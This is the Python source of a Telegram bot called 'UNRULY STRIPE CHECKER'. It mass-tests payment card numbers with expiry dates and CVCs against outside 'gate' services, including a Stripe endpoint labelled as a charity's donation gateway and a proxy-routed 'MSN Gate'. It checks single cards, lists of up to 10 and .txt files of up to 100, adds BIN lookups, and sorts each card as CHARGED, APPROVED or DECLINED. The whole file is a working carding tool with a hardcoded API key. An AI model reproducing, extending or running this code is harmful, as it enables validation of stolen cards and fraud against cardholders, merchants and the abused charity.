import os
import re
import asyncio
import html as html_module
import logging
import urllib.parse

import aiohttp
from telegram import Update, Document
from telegram.ext import ApplicationBuilder, CommandHandler, ContextTypes

# ─── CONFIG ──────────────────────────────────────────────
API_BASE    = "https://stripe-auth-api.up.railway.app/stipeauth"
API_STRIPE1 = "https://stripe-auth-api.up.railway.app/stripe1"

# MSN Gate
API_MSN     = "https://api.tojis.site/v1/msn"
API_KEY_MSN = os.environ.get("MSN_API_KEY", "toji_msn_sP1z7hrMioU2juy0a4K4GpU7Ol2EXBDW")

MAX_WORKERS = 3
MAX_MCHK    = 10
MAX_MTXT    = 100

# user_id -> proxy string (stored as normalized URL)
USER_PROXIES: dict[int, str] = {}

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

api_sem = asyncio.Semaphore(MAX_WORKERS)

# ─── HELPERS ─────────────────────────────────────────────
def mask_cc(cc: str) -> str:
    cc = cc.strip()
    if len(cc) >= 12:
        return f"{cc[:6]}******{cc[-4:]}"
    return "****"

def is_valid_cc(line: str) -> bool:
    return bool(re.fullmatch(r"\d{13,19}\|\d{1,2}\|\d{2,4}\|\d{3,4}", line.strip()))

def extract_cards(text: str):
    cards = []
    for line in re.split(r"[\r\n]+", text):
        line = line.strip()
        if line and is_valid_cc(line):
            cards.append(line)
    return cards

def parse_gate_result(data: dict, default_gateway: str):
    """
    Parse API response dict.
    Returns (success, response_text, price, site_info, gateway).
    """
    success = data.get("success", False)
    raw = data.get("result")

    if isinstance(raw, dict):
        response = raw.get("Response")
        if response is None:
            response = raw.get("result")
        response = str(response) if response is not None else "Unknown"
        price = raw.get("Price")          # None if absent
        site = raw.get("Site")
        gateway = raw.get("Gateway", default_gateway)
    else:
        response = str(raw) if raw is not None else "Unknown"
        price = None
        site = None
        gateway = default_gateway

    return success, response, price, site, gateway

def format_card_block(
    card: str,
    gateway: str,
    response: str,
    *,
    price: str | None = None,
    site_info: str | None = None,
    brand: str = "-",
    bin_type: str = "-",
    level: str = "-",
    bank: str = "-",
    country: str = "-",
    flag: str = "???",
) -> str:
    """Return the exact block format requested."""
    lines = [
        "━━━━━━━━━━━━━━━━━",
        f"Card ━ <code>{html_module.escape(card)}</code>",
        f"Gateway ━ {html_module.escape(str(gateway))}",
        "━━━━━━━━━━━━━━━━━",
        f"Response ━ {html_module.escape(str(response))}",
    ]
    if price is not None:
        lines.append(f"Price ━ {html_module.escape(str(price))}")
    if site_info:
        lines.append(f"Site ━ {html_module.escape(str(site_info))}")
    lines.append("━━━━━━━━━━━━━━━━━")
    lines.append(
        f"<pre>BIN: {html_module.escape(str(brand))} | {html_module.escape(str(bin_type))} | {html_module.escape(str(level))}\n"
        f"Bank: {html_module.escape(str(bank))}\n"
        f"Country: {html_module.escape(str(country))} {flag}</pre>"
    )
    return "\n".join(lines)

# ─── NEW: PROXY NORMALIZER ───────────────────────────────
def normalize_proxy(raw: str) -> tuple[str | None, str | None]:
    """
    Convert common proxy shorthand into a valid proxy URL.
    Returns (normalized_url, error_message).
    """
    raw = raw.strip()

    # Already a proper URL (http, https, socks4, socks5)
    if re.match(r'^(https?|socks4|socks4a|socks5)://', raw):
        return raw, None

    # Format: ip:port:user:pass  (exactly 3 colons)
    if raw.count(":") == 3:
        host, port, user, pwd = raw.split(":")
        if port.isdigit():
            return f"http://{user}:{pwd}@{host}:{port}", None
        return None, "Invalid port in proxy string"

    # Format: ip:port (no auth)
    if raw.count(":") == 1:
        host, port = raw.split(":")
        if port.isdigit():
            return f"http://{raw}", None
        return None, "Invalid port in proxy string"

    # Format: user:pass@host:port
    if "@" in raw and raw.count(":") >= 2:
        # Basic sanity: something@host:digits
        if re.search(r'@[^:]+:\d+$', raw):
            return f"http://{raw}", None

    return None, (
        "Could not parse proxy. Supported:\n"
        "• <code>ip:port:user:pass</code>\n"
        "• <code>user:pass@ip:port</code>\n"
        "• <code>http://user:pass@ip:port</code>\n"
        "• <code>socks5://user:pass@ip:port</code>"
    )

# ─── FIXED: PROXY TESTER ─────────────────────────────────
async def test_proxy(proxy_url: str):
    """
    Test proxy connectivity. Returns (ok, ip_or_None, error_message).
    """
    test_url = 'http://api.ipify.org?format=json'
    try:
        parsed = urllib.parse.urlparse(proxy_url)
        if not parsed.scheme or not parsed.hostname or not parsed.port:
            return False, None, "Malformed proxy URL"

        async with aiohttp.ClientSession() as session:
            async with session.get(
                test_url,
                proxy=proxy_url,
                timeout=aiohttp.ClientTimeout(total=20)
            ) as resp:
                if resp.status == 200:
                    try:
                        data = await resp.json()
                        return True, data.get('ip', 'Unknown'), None
                    except Exception:
                        text = await resp.text()
                        return True, text.strip()[:50], None
                return False, None, f"Test server returned HTTP {resp.status}"

    except aiohttp.ClientProxyConnectionError:
        return False, None, "Cannot connect to proxy host/port"
    except aiohttp.ClientHttpProxyError as e:
        status = getattr(e, 'status', 'unknown')
        return False, None, f"Proxy auth failed or rejected (HTTP {status})"
    except asyncio.TimeoutError:
        return False, None, "Connection timed out (20s)"
    except ValueError as e:
        return False, None, f"Invalid proxy URL: {e}"
    except Exception as e:
        err = str(e)
        if "Proxy" in err or "proxy" in err:
            return False, None, f"Proxy error: {err[:120]}"
        return False, None, f"Unexpected error: {err[:120]}"

# ─── BIN LOOKUP ──────────────────────────────────────────
async def get_bin_info(card_number: str):
    try:
        bin_number = card_number[:6]
        async with aiohttp.ClientSession() as session:
            async with session.get(
                f"https://bins.antipublic.cc/bins/{bin_number}",
                timeout=aiohttp.ClientTimeout(total=15)
            ) as res:
                if res.status != 200:
                    logger.warning(f"BIN lookup HTTP {res.status} for bin {bin_number}")
                    return "-", "-", "-", "-", "-", "???"
                try:
                    data = await res.json()
                    return (
                        data.get('brand', '-'),
                        data.get('type', '-'),
                        data.get('level', '-'),
                        data.get('bank', '-'),
                        data.get('country_name', '-'),
                        data.get('country_flag', '???')
                    )
                except Exception as e:
                    logger.error(f"BIN JSON parse error for bin {bin_number}: {e}")
                    return "-", "-", "-", "-", "-", "???"
    except Exception as e:
        logger.error(f"BIN lookup exception for {mask_cc(card_number)}: {e}")
        return "-", "-", "-", "-", "-", "???"

# ─── STRIPE GATE (Hardened) ────────────────────────────
async def call_check(session: aiohttp.ClientSession, cc: str, endpoint: str):
    async with api_sem:
        safe_cc = mask_cc(cc)
        try:
            url = f"{endpoint}?cc={cc}"
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=60)) as resp:
                if resp.status != 200:
                    logger.error(f"Stripe API HTTP {resp.status} | CC {safe_cc}")
                    return cc, {
                        "success": False,
                        "result": f"Gateway error (HTTP {resp.status}). Retry later."
                    }
                try:
                    data = await resp.json()
                except Exception:
                    body = (await resp.text())[:200]
                    logger.error(f"Stripe API non-JSON | CC {safe_cc} | Body: {body}")
                    return cc, {
                        "success": False,
                        "result": "Invalid gateway response. Contact admin."
                    }
                return cc, data

        except asyncio.TimeoutError:
            logger.error(f"Stripe API timeout | CC {safe_cc}")
            return cc, {"success": False, "result": "Gateway timed out. Retry later."}

        except Exception as e:
            logger.error(f"Stripe API exception | CC {safe_cc}: {e}")
            return cc, {"success": False, "result": "Network error. Retry later."}

# ─── MSN GATE (Hardened) ─────────────────────────────────
async def call_msn_check(session: aiohttp.ClientSession, cc: str, proxy: str):
    async with api_sem:
        safe_cc = mask_cc(cc)
        try:
            params = {
                "cc": cc,
                "proxy": proxy,
                "apikey": API_KEY_MSN,
            }
            query = urllib.parse.urlencode(params)
            url = f"{API_MSN}?{query}"

            async with session.get(url, timeout=aiohttp.ClientTimeout(total=60)) as resp:
                if resp.status != 200:
                    logger.error(f"MSN API HTTP {resp.status} | CC {safe_cc}")
                    return cc, {
                        "success": False,
                        "result": f"MSN Gateway error (HTTP {resp.status}). Retry later."
                    }
                try:
                    data = await resp.json()
                except Exception:
                    body = (await resp.text())[:200]
                    logger.error(f"MSN API non-JSON | CC {safe_cc} | Body: {body}")
                    return cc, {
                        "success": False,
                        "result": "Invalid MSN response. Contact admin."
                    }
                return cc, data

        except asyncio.TimeoutError:
            logger.error(f"MSN API timeout | CC {safe_cc}")
            return cc, {"success": False, "result": "MSN Gateway timed out. Retry later."}

        except Exception as e:
            logger.error(f"MSN API exception | CC {safe_cc}: {e}")
            return cc, {"success": False, "result": "MSN Network error. Retry later."}

# ─── COMMANDS ────────────────────────────────────────────
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = (
        "🔥 <b>UNRULY STRIPE CHECKER</b> 🔥\n\n"
        "👑 <b>Premium Stripe Auth Validation</b>\n"
        "⚡ <i>Fast • Concurrent • Reliable</i>\n\n"
        "📌 <u>Available Commands</u>:\n\n"
        "💳 <code>/chk cc|mm|yy|cvc</code>\n"
        "   └ Single card check (Stripe Gateway 1)\n\n"
        "💳 <code>/chk1 cc|mm|yy|cvc</code>\n"
        "   └ Single card check (Stripe Gateway 2 - DirectRelief)\n\n"
        "📋 <code>/mchk</code> <i>(reply to text or type cards)</i>\n"
        "   └ Mass check up to <b>10</b> cards (Stripe G1)\n\n"
        "📁 <code>/mtxt</code> <i>(reply to .txt file)</i>\n"
        "   └ File check up to <b>100</b> cards (Stripe G1)\n\n"
        "🧅 <code>/proxy ip:port:user:pass</code>\n"
        "   └ Set & test proxy for MSN Gate\n\n"
        "💠 <code>/msn cc|mm|yy|cvc</code>\n"
        "   └ Single MSN Gate check (requires /proxy)\n\n"
        "💠 <code>/mmsn</code> <i>(reply to text or type cards)</i>\n"
        "   └ Mass MSN Gate check up to <b>10</b> cards\n\n"
        "🛠 <b>Workers:</b> <code>3</code>\n"
        "🌐 <b>API:</b> <code>Live and ready to cook </code>\n\n"
        "<i>Type /chk to start cooking...</i>"
    )
    await update.message.reply_html(text)

# ─── FIXED: PROXY SETUP ──────────────────────────────────
async def set_proxy(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not context.args:
        await update.message.reply_html(
            "🧅 <b>MSN Proxy Setup</b>\n\n"
            "Supported formats:\n"
            "<code>ip:port:user:pass</code>\n"
            "<code>user:pass@ip:port</code>\n"
            "<code>http://user:pass@ip:port</code>\n"
            "<code>socks5://user:pass@ip:port</code>\n\n"
            "Usage:\n<code>/proxy ip:port:user:pass</code>"
        )
        return

    raw_proxy = " ".join(context.args).strip()
    normalized, err = normalize_proxy(raw_proxy)

    if not normalized:
        await update.message.reply_html(
            f"❌ <b>Invalid proxy format.</b>\n"
            f"<code>{html_module.escape(err or 'Unknown error')}</code>"
        )
        return

    test_msg = await update.message.reply_text("🌐 Testing proxy...")

    # SOCKS proxies cannot be tested by aiohttp without aiohttp-socks.
    # Save them but warn that local testing was skipped.
    if normalized.startswith(("socks4://", "socks4a://", "socks5://")):
        USER_PROXIES[user_id] = normalized
        await test_msg.edit_text(
            "⚠️ <b>SOCKS proxy saved.</b>\n"
            "<i>Local connectivity test skipped (SOCKS requires additional deps).</i>\n"
            f"Saved: <code>{html_module.escape(normalized)}</code>",
            parse_mode="HTML"
        )
        return

    ok, ip, err_info = await test_proxy(normalized)
    if not ok:
        # Save anyway so the user can still try MSN, but warn them.
        USER_PROXIES[user_id] = normalized
        await test_msg.edit_text(
            "⚠️ <b>Proxy test failed, but saved anyway.</b>\n"
            f"Reason: <code>{html_module.escape(err_info or 'Unknown')}</code>\n"
            f"Saved: <code>{html_module.escape(normalized)}</code>\n\n"
            "If the proxy works server-side for MSN, you're good to go.",
            parse_mode="HTML"
        )
        return

    USER_PROXIES[user_id] = normalized
    await test_msg.edit_text(
        "✅ <b>Proxy saved for MSN Gate.</b>\n"
        f"🌍 Detected IP: <code>{html_module.escape(ip)}</code>\n"
        f"Format: <code>{html_module.escape(normalized)}</code>",
        parse_mode="HTML"
    )

# ─── STRIPE SINGLE CHECKS (NO PRICE) ─────────────────────
async def chk(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_html(
            "⚠️ <b>Usage:</b> <code>/chk 4111111111111111|12|25|123</code>"
        )
        return

    cc = context.args[0].strip()
    if not is_valid_cc(cc):
        await update.message.reply_html(
            "❌ <b>Invalid format.</b> Use: <code>number|mm|yy|cvc</code>"
        )
        return

    msg = await update.message.reply_text("⏳ Checking card...")

    async with aiohttp.ClientSession() as session:
        _, data = await call_check(session, cc, API_BASE)

    success, response, price, site, gateway = parse_gate_result(data, "Stripe Auth")
    brand, bin_type, level, bank, country, flag = await get_bin_info(cc)

    block = format_card_block(
        cc, gateway, response,
        price=None, site_info=site,
        brand=brand, bin_type=bin_type, level=level,
        bank=bank, country=country, flag=flag
    )

    status = "APPROVED" if success else "DECLINED"
    emoji = "✅" if success else "❌"
    await msg.edit_text(f"{emoji} <b>{status}</b> {emoji}\n\n{block}", parse_mode="HTML")

async def chk1(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_html(
            "⚠️ <b>Usage:</b> <code>/chk1 4111111111111111|12|25|123</code>"
        )
        return

    cc = context.args[0].strip()
    if not is_valid_cc(cc):
        await update.message.reply_html(
            "❌ <b>Invalid format.</b> Use: <code>number|mm|yy|cvc</code>"
        )
        return

    msg = await update.message.reply_text("⏳ Checking card via DirectRelief Gateway...")

    async with aiohttp.ClientSession() as session:
        _, data = await call_check(session, cc, API_STRIPE1)

    success, response, price, site, gateway = parse_gate_result(data, "DirectRelief")
    brand, bin_type, level, bank, country, flag = await get_bin_info(cc)

    block = format_card_block(
        cc, gateway, response,
        price=None, site_info=site,
        brand=brand, bin_type=bin_type, level=level,
        bank=bank, country=country, flag=flag
    )

    status = "APPROVED" if success else "DECLINED"
    emoji = "✅" if success else "❌"
    await msg.edit_text(f"{emoji} <b>{status}</b> {emoji}\n\n{block}", parse_mode="HTML")

# ─── MSN SINGLE CHECK (PRICE + CHARGED) ──────────────────
async def msn(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    proxy = USER_PROXIES.get(user_id)

    if not proxy:
        await update.message.reply_html(
            "❌ <b>No proxy configured for MSN Gate.</b>\n\n"
            "Set one first with:\n<code>/proxy ip:port:user:pass</code>"
        )
        return

    if not context.args:
        await update.message.reply_html(
            "⚠️ <b>Usage:</b> <code>/msn cc|mm|yy|cvc</code>"
        )
        return

    cc = context.args[0].strip()
    if not is_valid_cc(cc):
        await update.message.reply_html(
            "❌ <b>Invalid format.</b> Use: <code>number|mm|yy|cvc</code>"
        )
        return

    msg = await update.message.reply_text("⏳ Checking MSN Gate...")

    async with aiohttp.ClientSession() as session:
        _, data = await call_msn_check(session, cc, proxy)

    success, response, price, site, gateway = parse_gate_result(data, "MSN Gate")
    brand, bin_type, level, bank, country, flag = await get_bin_info(cc)

    is_charged = isinstance(response, str) and "charged" in response.lower()

    if is_charged:
        status = "CHARGED"
        emoji = "💸"
    elif success:
        status = "APPROVED"
        emoji = "✅"
    else:
        status = "DECLINED"
        emoji = "❌"

    block = format_card_block(
        cc, gateway, response,
        price=price, site_info=site,
        brand=brand, bin_type=bin_type, level=level,
        bank=bank, country=country, flag=flag
    )

    await msg.edit_text(f"{emoji} <b>{status}</b> {emoji}\n\n{block}", parse_mode="HTML")

# ─── STRIPE MASS CHECK (NO PRICE) ────────────────────────
async def mchk(update: Update, context: ContextTypes.DEFAULT_TYPE):
    cards = []

    target = update.message.reply_to_message or update.message
    raw_text = target.text or target.caption
    if raw_text:
        cards.extend(extract_cards(raw_text))

    if context.args:
        for arg in context.args:
            arg = arg.strip()
            if is_valid_cc(arg) and arg not in cards:
                cards.append(arg)

    if not cards:
        await update.message.reply_html(
            "⚠️ <b>No valid cards found.</b>\n\n"
            "<b>Usage:</b>\n"
            "• Reply to a message with cards using <code>/mchk</code>\n"
            "• Or type: <code>/mchk 4111...|12|25|123 4012...|11|26|123</code>"
        )
        return

    truncated = False
    if len(cards) > MAX_MCHK:
        cards = cards[:MAX_MCHK]
        truncated = True

    msg = await update.message.reply_text(
        f"⏳ Checking <b>{len(cards)}</b> cards with 3 workers...", parse_mode="HTML"
    )

    async with aiohttp.ClientSession() as session:
        tasks = [call_check(session, cc, API_BASE) for cc in cards]
        results = await asyncio.gather(*tasks)

    bin_tasks = [get_bin_info(cc) for cc, _ in results]
    bin_infos = await asyncio.gather(*bin_tasks)

    approved = []
    declined = []

    for (cc, data), (brand, bin_type, level, bank, country, flag) in zip(results, bin_infos):
        success, response, price, site, gateway = parse_gate_result(data, "Stripe Auth")
        if success:
            approved.append((cc, gateway, response, site, brand, bin_type, level, bank, country, flag))
        else:
            declined.append((cc, response, brand, flag))

    total, a_count, d_count = len(results), len(approved), len(declined)

    lines = []
    lines.append("🔥 <b>UNRULY STRIPE CHECKER</b> 🔥")
    lines.append(f"📊 <b>Mass Check Report</b>\n")

    if approved:
        lines.append(f"🟢 <b>APPROVED — {a_count}</b>\n")
        for cc, gw, resp, site, brand, bin_type, level, bank, country, flag in approved:
            block = format_card_block(
                cc, gw, resp,
                price=None, site_info=site,
                brand=brand, bin_type=bin_type, level=level,
                bank=bank, country=country, flag=flag
            )
            lines.append(block)
            lines.append("")

    if declined:
        lines.append(f"🔴 <b>DECLINED — {d_count}</b>\n")
        for cc, resp, brand, flag in declined[:15]:
            lines.append(
                f"💳 <code>{html_module.escape(cc)}</code> → "
                f"<code>{html_module.escape(str(resp))}</code> "
                f"[{html_module.escape(str(brand))} {flag}]"
            )
        if len(declined) > 15:
            lines.append(f"... and <b>{len(declined) - 15}</b> more declined")

    if truncated:
        lines.append("\n⚠️ <i>Truncated to first 10 cards</i>")

    lines.append("\n⚡ <i>Checked by UNRULY STRIPE CHECKER</i>")

    final = "\n".join(lines)
    if len(final) > 4000:
        final = final[:4000] + "\n\n<i>Message truncated.</i>"

    await msg.edit_text(final, parse_mode="HTML")

# ─── MSN MASS CHECK (PRICE + CHARGED) ────────────────────
async def mmsn(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    proxy = USER_PROXIES.get(user_id)

    if not proxy:
        await update.message.reply_html(
            "❌ <b>No proxy configured for MSN Gate.</b>\n\n"
            "Set one first with:\n<code>/proxy ip:port:user:pass</code>"
        )
        return

    cards = []

    target = update.message.reply_to_message or update.message
    raw_text = target.text or target.caption
    if raw_text:
        cards.extend(extract_cards(raw_text))

    if context.args:
        for arg in context.args:
            arg = arg.strip()
            if is_valid_cc(arg) and arg not in cards:
                cards.append(arg)

    if not cards:
        await update.message.reply_html(
            "⚠️ <b>No valid cards found.</b>\n\n"
            "<b>Usage:</b>\n"
            "• Reply to a message with cards using <code>/mmsn</code>\n"
            "• Or type: <code>/mmsn 4111...|12|25|123 4012...|11|26|123</code>"
        )
        return

    truncated = False
    if len(cards) > MAX_MCHK:
        cards = cards[:MAX_MCHK]
        truncated = True

    msg = await update.message.reply_text(
        f"⏳ MSN Gate checking <b>{len(cards)}</b> cards...", parse_mode="HTML"
    )

    async with aiohttp.ClientSession() as session:
        tasks = [call_msn_check(session, cc, proxy) for cc in cards]
        results = await asyncio.gather(*tasks)

    bin_tasks = [get_bin_info(cc) for cc, _ in results]
    bin_infos = await asyncio.gather(*bin_tasks)

    charged = []
    approved = []
    declined = []

    for (cc, data), (brand, bin_type, level, bank, country, flag) in zip(results, bin_infos):
        success, response, price, site, gateway = parse_gate_result(data, "MSN Gate")
        is_charged = isinstance(response, str) and "charged" in response.lower()

        if is_charged:
            charged.append((cc, gateway, response, price, site, brand, bin_type, level, bank, country, flag))
        elif success:
            approved.append((cc, gateway, response, price, site, brand, bin_type, level, bank, country, flag))
        else:
            declined.append((cc, response, brand, flag))

    total = len(results)
    c_count = len(charged)
    a_count = len(approved)
    d_count = len(declined)

    lines = []
    lines.append("🔥 <b>UNRULY STRIPE CHECKER</b> 🔥")
    lines.append(f"📊 <b>MSN Gate Mass Report</b>\n")

    if charged:
        lines.append(f"💸 <b>CHARGED — {c_count}</b>\n")
        for cc, gw, resp, price, site, brand, bin_type, level, bank, country, flag in charged:
            block = format_card_block(
                cc, gw, resp,
                price=price, site_info=site,
                brand=brand, bin_type=bin_type, level=level,
                bank=bank, country=country, flag=flag
            )
            lines.append(block)
            lines.append("")

    if approved:
        lines.append(f"🟢 <b>APPROVED — {a_count}</b>\n")
        for cc, gw, resp, price, site, brand, bin_type, level, bank, country, flag in approved:
            block = format_card_block(
                cc, gw, resp,
                price=price, site_info=site,
                brand=brand, bin_type=bin_type, level=level,
                bank=bank, country=country, flag=flag
            )
            lines.append(block)
            lines.append("")

    if declined:
        lines.append(f"🔴 <b>DECLINED — {d_count}</b>\n")
        for cc, resp, brand, flag in declined[:15]:
            lines.append(
                f"💳 <code>{html_module.escape(cc)}</code> → "
                f"<code>{html_module.escape(str(resp))}</code> "
                f"[{html_module.escape(str(brand))} {flag}]"
            )
        if len(declined) > 15:
            lines.append(f"... and <b>{len(declined) - 15}</b> more declined")

    if truncated:
        lines.append("\n⚠️ <i>Truncated to first 10 cards</i>")

    lines.append("\n⚡ <i>MSN Gate — UNRULY CHECKER</i>")

    final = "\n".join(lines)
    if len(final) > 4000:
        final = final[:4000] + "\n\n<i>Message truncated.</i>"

    await msg.edit_text(final, parse_mode="HTML")

# ─── FILE CHECK (STRIPE — NO PRICE) ──────────────────────
async def mtxt(update: Update, context: ContextTypes.DEFAULT_TYPE):
    doc = None
    if update.message.document:
        doc = update.message.document
    elif update.message.reply_to_message and update.message.reply_to_message.document:
        doc = update.message.reply_to_message.document

    if not doc:
        await update.message.reply_html(
            "⚠️ <b>Reply to a .txt file</b> with <code>/mtxt</code> to check it.\n"
            "Max <b>100</b> cards per file."
        )
        return

    if not doc.file_name.lower().endswith(".txt"):
        await update.message.reply_html("❌ Only <b>.txt</b> files are supported.")
        return

    try:
        file = await doc.get_file()
        byte_arr = await file.download_as_bytearray()
        content = byte_arr.decode("utf-8", errors="ignore")
    except Exception as e:
        logger.error(f"File download error: {e}")
        await update.message.reply_html(
            "❌ <b>Download Error.</b> Please retry."
        )
        return

    cards = extract_cards(content)
    if not cards:
        await update.message.reply_html("❌ <b>No valid cards found in file.</b>")
        return

    truncated = False
    if len(cards) > MAX_MTXT:
        cards = cards[:MAX_MTXT]
        truncated = True

    msg = await update.message.reply_text(
        f"📁 <b>{html_module.escape(doc.file_name)}</b> loaded: <b>{len(cards)}</b> cards.\n"
        f"⏳ Starting <b>3-worker</b> check...",
        parse_mode="HTML",
    )

    async with aiohttp.ClientSession() as session:
        tasks = [call_check(session, cc, API_BASE) for cc in cards]
        results = await asyncio.gather(*tasks)

    bin_tasks = [get_bin_info(cc) for cc, _ in results]
    bin_infos = await asyncio.gather(*bin_tasks)

    approved = []
    declined = []

    for (cc, data), (brand, bin_type, level, bank, country, flag) in zip(results, bin_infos):
        success, response, price, site, gateway = parse_gate_result(data, "Stripe Auth")
        if success:
            approved.append((cc, gateway, response, site, brand, bin_type, level, bank, country, flag))
        else:
            declined.append((cc, response, brand, flag))

    total, a_count, d_count = len(results), len(approved), len(declined)

    lines = []
    lines.append("🚀 <b>UNRULY STRIPE CHECKER — FILE REPORT</b> 🚀")
    lines.append(f"📁 File: <code>{html_module.escape(doc.file_name)}</code>\n")

    if approved:
        lines.append(f"🟢 <b>APPROVED — {a_count}</b>\n")
        for cc, gw, resp, site, brand, bin_type, level, bank, country, flag in approved:
            block = format_card_block(
                cc, gw, resp,
                price=None, site_info=site,
                brand=brand, bin_type=bin_type, level=level,
                bank=bank, country=country, flag=flag
            )
            lines.append(block)
            lines.append("")

    if declined:
        lines.append(f"🔴 <b>DECLINED — {d_count}</b>\n")
        for cc, resp, brand, flag in declined[:20]:
            lines.append(
                f"💳 <code>{html_module.escape(cc)}</code> → "
                f"<code>{html_module.escape(str(resp))}</code> "
                f"[{html_module.escape(str(brand))} {flag}]"
            )
        if len(declined) > 20:
            lines.append(f"... and <b>{len(declined) - 20}</b> more declined")

    if truncated:
        lines.append("\n⚠️ <i>File truncated to first 100 cards</i>")

    lines.append("\n⚡ <i>Powered by UNRULY STRIPE CHECKER</i>")

    final = "\n".join(lines)
    if len(final) > 4000:
        final = final[:4000] + "\n\n<i>Report truncated due to length.</i>"

    await msg.edit_text(final, parse_mode="HTML")

# ─── MAIN ───────────────────────────────────────────────
def main():
    token = os.environ.get("BOT_TOKEN")
    if not token:
        raise ValueError("❌ BOT_TOKEN environment variable not set!")

    app = (
        ApplicationBuilder()
        .token(token)
        .concurrent_updates(True)
        .build()
    )

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("proxy", set_proxy))
    app.add_handler(CommandHandler("chk", chk))
    app.add_handler(CommandHandler("chk1", chk1))
    app.add_handler(CommandHandler("msn", msn))
    app.add_handler(CommandHandler("mchk", mchk))
    app.add_handler(CommandHandler("mmsn", mmsn))
    app.add_handler(CommandHandler("mtxt", mtxt))

    logger.info("🤖 UNRULY STRIPE CHECKER started polling...")
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
